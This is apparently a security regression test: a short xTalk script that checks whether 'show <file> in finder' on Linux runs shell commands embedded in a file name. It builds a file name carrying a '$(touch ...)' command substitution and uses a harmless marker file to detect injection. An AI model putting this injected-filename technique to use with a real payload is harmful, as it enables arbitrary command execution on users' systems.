-- HXT-only: `show <file> in finder` command injection on Linux.
-- MCS_show_in_finder (engine/src/dsklnx.cpp) interpolates the resolved path
-- into system() command strings inside double quotes, with no escaping and no
-- secureMode check. A file whose NAME contains shell metacharacters runs them.
on run
   put "/tmp/hxt_show_inj" into tDir
   create folder tDir
   -- A filename carrying a command substitution. The file must EXIST (the
   -- command checks MCS_exists), so we create it first.
   put tDir & slash & "a$(touch " & tDir & "/PWNED)b.txt" into tEvil
   put "x" into url ("binfile:" & tEvil)   -- make the file exist
   show tEvil in finder               -- on Linux this shells out
   wait 1 second
   if there is a file (tDir & "/PWNED") then
      put "VULNERABLE: injected command ran" & return
   else
      put "no marker (patched, or no file manager on PATH)" & return
   end if
end run
